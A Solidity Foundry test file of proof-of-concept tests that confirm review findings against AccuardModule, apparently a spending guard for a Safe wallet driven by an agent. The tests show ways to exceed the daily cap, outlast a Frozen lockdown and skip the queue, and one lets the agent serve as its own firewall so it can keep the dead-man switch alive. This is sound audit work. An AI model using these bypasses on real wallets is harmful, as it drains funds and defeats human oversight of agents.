// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.28;

import {Base} from "./utils/Base.t.sol";
import {AccuardModule} from "../src/AccuardModule.sol";

/// @dev Confirmation tests for the review findings. Each test passes when the weakness is present.
contract ReviewPoC is Base {
    /// 1. Payments at or below queueAbove never queue and never need a co-signature, so a full
    ///    daily cap reaches a brand-new address in one block.
    function test_poc_splitUnderQueueThreshold() public {
        for (uint256 i; i < 30; ++i) {
            assertEq(exec(address(usdc), 0, transferData(attacker, 100e6)), 0); // 0 = ran now, not queued
        }
        assertEq(usdc.balanceOf(attacker), 3_000e6);
    }

    /// 2. One allowlist serves recipients and spenders, and Frozen does not stop an allowance
    ///    that was granted earlier.
    function test_poc_frozenDoesNotStopExistingAllowance() public {
        exec(address(usdc), 0, approveData(alice, 500e6)); // alice was allowlisted as a recipient
        vm.prank(guardian);
        module.raiseLockdown(AccuardModule.Level.Frozen);
        vm.prank(alice);
        usdc.transferFrom(address(safe), alice, 500e6);
        assertEq(usdc.balanceOf(alice), 500e6);
    }

    /// 3. Approvals are capped per day when granted, not when used: unused allowances to several
    ///    allowlisted spenders add up and can all be pulled on one day, above dailyCap.
    function test_poc_allowancesAccumulateAcrossDays() public {
        address[5] memory s = [makeAddr("s1"), makeAddr("s2"), makeAddr("s3"), makeAddr("s4"), makeAddr("s5")];
        for (uint256 i; i < 5; ++i) {
            loosen(abi.encodeCall(AccuardModule.setAllowlisted, (s[i], true)));
        }
        vm.prank(firewall);
        module.heartbeat();
        for (uint256 i; i < 3; ++i) {
            execCosigned(address(usdc), 0, approveData(s[i], 1_000e6)); // day 1: the whole cap
        }
        vm.warp(vm.getBlockTimestamp() + 1 days + 1);
        vm.prank(firewall);
        module.heartbeat();
        for (uint256 i = 3; i < 5; ++i) {
            execCosigned(address(usdc), 0, approveData(s[i], 1_000e6)); // day 2
        }
        uint256 before = usdc.balanceOf(address(safe));
        for (uint256 i; i < 5; ++i) {
            vm.prank(s[i]);
            usdc.transferFrom(address(safe), s[i], 1_000e6);
        }
        assertEq(before - usdc.balanceOf(address(safe)), 5_000e6); // dailyCap is 3,000
    }

    /// 4. One small queued payment makes an address known for good; later payments up to
    ///    maxPerTx skip the queue.
    function test_poc_knownAfterOneSmallQueuedPayment() public {
        bytes memory small = transferData(bob, 101e6);
        uint256 id = exec(address(usdc), 0, small);
        assertEq(id, 1);
        vm.warp(vm.getBlockTimestamp() + 1 days);
        vm.prank(firewall);
        module.heartbeat();
        vm.prank(agent);
        module.executeQueued(id, address(usdc), 0, small);
        assertEq(exec(address(usdc), 0, transferData(bob, 500e6)), 0);
        assertEq(usdc.balanceOf(bob), 601e6);
    }

    /// 5. The agent may also be the firewall: it can then keep the dead-man switch alive itself.
    function test_poc_agentCanBeFirewall() public {
        AccuardModule.InitParams memory p = defaultParams();
        p.firewall = agent;
        safeExec(address(moduleFactory), 0, abi.encodeCall(moduleFactory.deployModule, (p, bytes32(uint256(7)))));
        AccuardModule m = AccuardModule(moduleFactory.predictModule(address(safe), bytes32(uint256(7))));
        vm.prank(agent);
        m.heartbeat();
        assertEq(m.firewall(), m.agent());
    }
}
